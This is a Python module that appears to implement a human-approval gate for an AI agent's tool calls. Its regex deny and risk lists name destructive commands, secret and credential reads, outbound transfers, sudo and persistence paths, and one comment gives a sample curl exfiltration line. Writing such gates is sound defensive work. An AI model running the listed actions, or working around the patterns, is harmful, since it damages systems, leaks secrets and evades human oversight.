from __future__ import annotations

import enum
import re
from typing import Any


class Risk(enum.Enum):
    """A tool call's risk, decided by code -- never by the model.

    SAFE  -> run without asking (routine work).
    RISKY -> ask a human (one of the four gated categories).
    DENY  -> refuse in code, never even prompt.
    """

    SAFE = "safe"
    RISKY = "risky"
    DENY = "deny"


DENY_MESSAGE = (
    "This action is disabled. OAuth connect must go through the controlled "
    "flow, not the synthesized auth tool."
)

# --- deny (never allow, never ask) ---
_DENY_MCP = re.compile(r"^mcp__.+__(authenticate|complete_authentication)$")
# Looks like a read, but returns the kubeconfig with its tokens. The sandbox cannot help: the
# server runs outside it. No approval either, because a person would be approving a leak.
_DENY_CREDENTIAL_READ = re.compile(r"^mcp__.+__configuration_view$")
CREDENTIAL_READ_MESSAGE = (
    "This tool returns credentials, so it is disabled. To see which clusters you can reach, "
    "use configuration_contexts_list."
)

# --- Bash command patterns, per category. Matched case-insensitively against
#     the *verbatim* command string. This table IS the security surface: adding
#     a hole here silently widens what runs unattended. Review it as such. ---
#     A force flag can be combined-short (-rf), separated (-r -f / -f -r), or
#     long (--force, --recursive --force) -- match a force flag in any of
#     those forms, in any order relative to other flags, without flagging a
#     plain (non-force) rm or git clean.
_FORCE_FLAG = r"(?:-[a-zA-Z]+\s+|--\w+\s+)*(?:-[a-zA-Z]*f[a-zA-Z]*\b|--force\b)"

# --- rm: recursion, or a dangerous target -- NOT the force flag on its own ---
#
# `\brm\s+<force flag>` used to be the whole rule, so `rm -f slide-*.jpg` read as
# destructive. That is a scratch-file cleanup the pptx skill's own workflow
# PRESCRIBES ("The `rm` clears stale images from prior runs"), so jean gated a
# command its own skill told the agent to run -- and "Always allow" could not
# absorb it, because the surrounding compound command varied by one argument
# between attempts (`tail -20` vs `tail -5`), which the CLI's narrow suggested
# pattern does not match.
#
# What actually distinguishes danger is recursion and the target, not `-f`:
# `rm -f one-file` removes what it names, while `rm -rf dir` removes a tree and
# `rm -f /etc/resolv.conf` breaks the box. So both of those still ask, and the
# force flag alone no longer does.
_RECURSIVE_FLAG = r"(?:-[a-zA-Z]+\s+|--\w+\s+)*(?:-[a-zA-Z]*r[a-zA-Z]*\b|--recursive\b)"
# An ABSOLUTE (or `~`) target is dangerous by default; the two scratch locations
# are the exceptions. Enumerating dangerous directories was the first attempt and
# it leaked -- `rm --force /data` slipped through a list of /etc, /usr, /var and
# friends. Default-deny is the only version that holds: anything absolute asks
# unless it is somewhere the agent is supposed to be scribbling.
#
#   /tmp/...        -- where the document skills stage their work
#   .../workspaces/ -- jean's own per-thread scratch dir (settings.home/workspaces)
#
# A relative target (`slide-*.jpg`, `./build/x`) never matches: it can only reach
# the agent's own working directory. Recursion is handled separately above and
# overrides both exemptions, so `rm -rf /tmp/build` still asks.
_RM_ABSOLUTE_TARGET = r"(?!\S*/workspaces/)(?:~|/(?!tmp\b))"
_DESTRUCTIVE = re.compile(
    rf"""
    \brm\s+{_RECURSIVE_FLAG}      # rm -rf / -r -f / -f -r / --recursive: a whole tree
    | \brm\s+(?:-\S+\s+|--\S+\s+)*{_RM_ABSOLUTE_TARGET}   # rm at an absolute path
    | \bgit\s+reset\s+--hard\b
    | \bgit\s+clean\s+{_FORCE_FLAG}
    | \bkubectl\s+delete\b
    | \bdrop\s+(table|database|schema)\b
    | \btruncate\b
    | \bdelete\s+from\b
    | \bmkfs\b
    | \bdd\s+if=
    # A redirect into /dev/ EXCEPT the pseudo-devices that appear in ordinary
    # commands. `>\s*/dev/` on its own matched `2>/dev/null` -- the commonest
    # shell idiom there is -- so every command that silenced stderr was
    # classified destructive and interrupted a human for an `ls`. Measured
    # against real traffic before this fix: 2 of 155 tool calls prompted, and
    # both were `ls ... 2>/dev/null`.
    #
    # Excluding rather than enumerating block devices is deliberate: an
    # unfamiliar node under /dev/ still asks, so `> /dev/some-new-thing` is
    # RISKY by default. Only the handful of targets that are harmless BY
    # DEFINITION are listed. Note this deliberately still fires on any fd
    # (`2> /dev/sdb` is a device write however you spell it).
    | >\s*/dev/(?!(?:null|zero|stdout|stderr|tty|fd/)\b)
    """,
    re.IGNORECASE | re.VERBOSE,
)
_SECRETS = re.compile(
    r"""
    (^|[\s/])\.env(\b|$)
    | \bid_rsa\b
    | \.pem\b | \.key\b
    | \bvault\b
    | \bkubectl\b.*\bsecret
    | \bcredentials?\b
    | \.ssh/
    | \bprintenv\b
    | \becho\b.*\$\{?\w*(?:KEY|TOKEN|SECRET|PASSWORD)\w*\b
    """,
    re.IGNORECASE | re.VERBOSE,
)
_EXTERNAL = re.compile(
    r"""
    \bscp\b
    | \brsync\b.*(?:@[\w.-]+:|::)
    | \bgh\s+pr\s+create\b
    | \b(npm|pip|cargo|gem)\s+publish\b
    | \bgit\s+push\b
    | \bsendmail\b | \bmailx\b
    """,
    re.IGNORECASE | re.VERBOSE,
)
_PROD_INFRA = re.compile(
    r"""
    \bkubectl\s+(apply|rollout|scale|patch|drain|cordon|edit)\b
    | \bterraform\s+(apply|destroy)\b
    | \bhelm\s+(install|upgrade|uninstall)\b
    | \b(pip|pip3)\s+install\b
    | \bnpm\s+(install|ci)\b
    | \b(apt|apt-get|yum|brew)\s+install\b
    | \bdocker\s+push\b
    """,
    re.IGNORECASE | re.VERBOSE,
)
# --- privilege escalation: running as another (usually root) user ---
_PRIVESC = re.compile(r"\bsudo\b|\bdoas\b", re.IGNORECASE)
_BASH_RISK = (_DESTRUCTIVE, _SECRETS, _EXTERNAL, _PROD_INFRA, _PRIVESC)

# --- file paths that mean secrets or other sensitive persistence/exec
#     vectors, for Write/Edit ---
_SECRET_PATH = re.compile(
    r"""
    (^|/)\.env(\.|$)
    | /\.ssh/
    | \bid_rsa\b
    | \.pem$ | \.key$
    | /secrets?/
    | \bcredentials?\b
    | (^|/)etc/
    | \.bashrc\b | \.bash_profile\b | \.zshrc\b | \.profile\b
    | /\.kube/config\b
    | /\.git/hooks/
    | \bauthorized_keys\b
    """,
    re.IGNORECASE | re.VERBOSE,
)
_FILE_TOOLS = {"Write", "Edit", "MultiEdit", "NotebookEdit", "Read"}

# --- native tools that reach outside the box: always external/outbound ---
_WEB_TOOLS = {"WebFetch", "WebSearch"}

# --- MCP tool ids whose verb is a mutation worth a human. `(?<!un)cordon`
#     matches `cordon`/`nodes_cordon` but not `uncordon`/`nodes_uncordon`. ---
#
# This list is the ONLY thing standing between a plugin's write tool and an
# unattended production change: plugin MCP tools are deliberately kept out of
# `allowed_tools` so every call reaches here, and a verb that is missing means
# the call is auto-allowed in silence. A gap is therefore not a missing prompt,
# it is a missing boundary -- which is exactly how it was found. Adding an Argo
# CD server surfaced three tools that changed production and never asked:
#
#   sync_application     -- a sync IS the deploy
#   run_resource_action  -- how `restart` (and any other Lua action) is invoked
#   update_application   -- `update` was never in this list at all, so retargeting
#                           an app's revision was silent too
#
# So the additions are the whole class, not just the three: things that make
# something happen elsewhere (`trigger`, `run_<x>_action`), things that move a
# release (`rollback`, `promote`, `abort`), and things that stop or restart
# reconciliation (`sync`, `(?<!un)suspend`, `resume`). Better to over-ask on a
# read whose name sounds like a verb than to under-ask on a deploy.
#
# `run_\w*_action` rather than a bare `action`: `get_resource_actions` LISTS the
# actions available on a resource, which is how the agent discovers `restart`
# before asking to run it. Gating the lookup would mean needing approval merely
# to find out what could be asked for.
#
# `merge` is the same kind of gap, found while exempting the PR-preparation tools
# below: `merge_pull_request` matched no verb here, so an agent could land a change
# on a default branch unattended while asking permission to open the PR.
#
# `append` and `insert` are the same kind of gap: Portico's Google tools
# (`gdocs__append_text`, `gdocs__insert_text`, `gsheets__append_values`) write into
# a real document while matching no verb above, so they ran unasked.
_MCP_RISK = re.compile(
    r"(delete|apply|rollout|scale|restart|drain|(?<!un)cordon|destroy|create|patch"
    r"|evict|replace|remove|terminate|update|sync|run_\w*_action|trigger"
    r"|rollback|promote|abort|(?<!un)suspend|resume|merge|append|insert)",
    re.IGNORECASE,
)

# --- GitHub tools that only ever produce a reviewable proposal ---
#
# `_MCP_RISK` matches the verb anywhere in the tool id, so every step of opening a
# pull request read as a production change: `create_branch`, `create_or_update_file`
# (once PER FILE) and `create_pull_request` each interrupted a human, three or more
# clicks for one PR. "Always allow" could not absorb it either, because the CLI's
# suggested rule names one tool and the next step is a different tool.
#
# None of these four reach production. A branch, a commit on that branch and a PR
# are the artifact a human reviews before anything ships, so gating them asks for
# approval to ask for approval. What actually lands a change still asks:
# `merge_pull_request` and `delete_*` keep matching `_MCP_RISK` below.
#
# Anchored at `$` and requiring the `github__` segment so this exempts the named
# tools only, under either id shape (`mcp__github__...` direct, or
# `mcp__<gateway>__github__...` when a gateway namespaces the provider). A new
# GitHub write tool is RISKY until someone adds it here deliberately.
_MCP_GITHUB_PROPOSAL = re.compile(
    r"github__(create_branch|create_or_update_file|push_files|create_pull_request)$",
    re.IGNORECASE,
)


# --- fetch (curl/wget) ------------------------------------------------------
#
# Always asks, whatever the method. A GET looks like reading, but the URL itself can carry
# data out (`curl "https://elsewhere/?q=$(cat report)"`, or the text typed straight in), and
# no pattern tells a harmless address from one that collects what it is sent. Reading a web
# page has its own tool, which asks too.
#
# This is a courtesy to the approver, not a boundary: a script can open a connection without
# either program.
_FETCH_CMD = re.compile(r"\b(?:curl|wget)\b", re.IGNORECASE)


# --- MCP tools that run without asking ---------------------------------------
#
# Ask unless it is known to be fine. It used to be the other way round, with a list of verbs
# that ask, and every verb nobody had thought of ran unattended: `install`, `manage`, `write`,
# `publish`, `disconnect`. A missing entry here costs one click. A missing entry there cost a
# change nobody approved.
#
# A read is a tool whose own name says so. `_MCP_RISK` is checked first, so
# `get_or_create_x` still asks. Not the server's readOnlyHint: it is the server's opinion,
# and one that returned cluster tokens carried it.
_READ_WORDS = frozenset(
    [
        "get",
        "list",
        "search",
        "read",
        "query",
        "find",
        "fetch",
        "describe",
        "show",
        "view",
        "lookup",
        "count",
        "check",
        "status",
        "health",
        "analyze",
        "diff",
        "suggest",
        "validate",
        "render",
        "export",
        "download",
        "log",
        "logs",
        "top",
        "summary",
        "info",
    ]
)
# Writes that are fine unattended, because what they make is for a person to look at.
_MCP_ALLOWED = re.compile(
    r"""(
      jira__add_comment
    | github__(add_issue_comment|add_reply_to_pull_request_comment|add_comment_to_pending_review)
    | superset__(generate_chart|generate_dashboard|generate_explore_link)
    | grafana__generate_deeplink
    )$""",
    re.IGNORECASE | re.VERBOSE,
)


def _mcp_is_safe(tool_name: str, tool_input: dict[str, Any]) -> bool:
    if tool_name.startswith("mcp__jean_"):
        return True  # jean's own tools, which do their own asking
    if _MCP_GITHUB_PROPOSAL.search(tool_name) or _MCP_ALLOWED.search(tool_name):
        return True
    if tool_name.endswith("__grafana_api_request"):  # any endpoint, so the method decides
        return str(tool_input.get("method") or "").upper() == "GET"
    if _MCP_RISK.search(tool_name):
        return False
    words = re.split(r"[_\-]+", re.sub(r"(?<=[a-z])(?=[A-Z])", "_", tool_name.rsplit("__", 1)[-1]))
    return any(word.lower() in _READ_WORDS for word in words)


def deny_message(tool_name: str) -> str:
    return CREDENTIAL_READ_MESSAGE if _DENY_CREDENTIAL_READ.match(tool_name) else DENY_MESSAGE


def classify_risk(tool_name: str, tool_input: dict[str, Any]) -> Risk:
    """Deterministic risk of a tool call. Pure; reads structured args only."""
    if _DENY_MCP.match(tool_name) or _DENY_CREDENTIAL_READ.match(tool_name):
        return Risk.DENY

    if tool_name == "Bash":
        command = str(tool_input.get("command", ""))
        if any(pat.search(command) for pat in _BASH_RISK):
            return Risk.RISKY
        if _FETCH_CMD.search(command):
            return Risk.RISKY
        return Risk.SAFE

    if tool_name in _FILE_TOOLS:
        path = str(tool_input.get("file_path") or tool_input.get("notebook_path") or "")
        return Risk.RISKY if _SECRET_PATH.search(path) else Risk.SAFE

    if tool_name in _WEB_TOOLS:
        # Native web tools always reach outside the box -- external/outbound.
        return Risk.RISKY

    if tool_name.startswith("mcp__"):
        return Risk.SAFE if _mcp_is_safe(tool_name, tool_input) else Risk.RISKY

    return Risk.SAFE


# --- Thread grants: which RISKY calls a grant may NOT cover --------------------
#
# An approver can "Approve for this thread": every later RISKY call in that thread
# then runs without a new click, for a bounded time (Settings.thread_grant_hours).
# That is what stops the micro-approval loop -- `pip install x` approved, then
# `python -m pip install x && python chart.py` asking again.
#
# A grant is consent to the thread's WORK, not a blank cheque. `is_critical`
# names the calls that still ask every time, grant or not: the ones whose damage
# is a security problem or lands outside the thread -- secrets, privilege,
# destruction, production infrastructure, exfiltration, and landing changes on a
# default branch. Like classify_risk it is pure and reads structured args only;
# the model never decides what is critical.
_CRITICAL_EXTERNAL = re.compile(
    r"""
    \bscp\b
    | \brsync\b.*(?:@[\w.-]+:|::)
    | \b(npm|pip|cargo|gem)\s+publish\b
    | \bsendmail\b | \bmailx\b
    | \bgit\s+push\b.*(?:\s--force\b|\s-f\b|\s--force-with-lease\b|\s\+\S|\b(?:main|master)\b)
    | \bgh\s+pr\s+merge\b
    """,
    re.IGNORECASE | re.VERBOSE,
)
_CRITICAL_INFRA = re.compile(
    r"""
    \bkubectl\s+(apply|rollout|scale|patch|drain|cordon|edit|delete|create|replace|exec)\b
    | \bterraform\s+(apply|destroy|import|state)\b
    | \bhelm\s+(install|upgrade|uninstall|rollback)\b
    | \bdocker\s+push\b
    | \bargocd\b
    """,
    re.IGNORECASE | re.VERBOSE,
)
# MCP verbs that destroy, land, share, or act on running infrastructure. Plain
# create/update/append/insert/replace/patch on collaboration tools (docs, sheets,
# tickets, calendar) stay grantable.
_MCP_CRITICAL = re.compile(
    r"(delete|destroy|remove|terminate|drain|(?<!un)cordon|evict|merge|rollback|promote"
    r"|sync|apply|restart|scale|trigger|abort|(?<!un)suspend|resume|run_\w*_action"
    r"|permission|share|install|publish|revoke|connect|fork|_write$|manage_.*(?:owner|role))",
    re.IGNORECASE,
)
# Servers whose every write acts on live infrastructure.
_MCP_INFRA_SERVER = re.compile(r"^mcp__[^_]*_?(kubectl|kubernetes|argocd|terraform)", re.IGNORECASE)


def is_critical(tool_name: str, tool_input: dict[str, Any]) -> bool:
    """For a RISKY call: must it ask even inside a granted thread?"""
    if tool_name == "Bash":
        command = str(tool_input.get("command", ""))
        if any(p.search(command) for p in (_DESTRUCTIVE, _SECRETS, _PRIVESC)):
            return True
        if _CRITICAL_EXTERNAL.search(command) or _CRITICAL_INFRA.search(command):
            return True
        # One approval is for one address. A thread grant must not cover the next.
        return bool(_FETCH_CMD.search(command))
    if tool_name == "WebFetch":
        return True  # for the same reason
    if tool_name in _FILE_TOOLS:
        path = str(tool_input.get("file_path") or tool_input.get("notebook_path") or "")
        return bool(_SECRET_PATH.search(path))
    if tool_name.startswith("mcp__"):
        if _MCP_INFRA_SERVER.search(tool_name):
            return True
        return bool(_MCP_CRITICAL.search(tool_name))
    return False
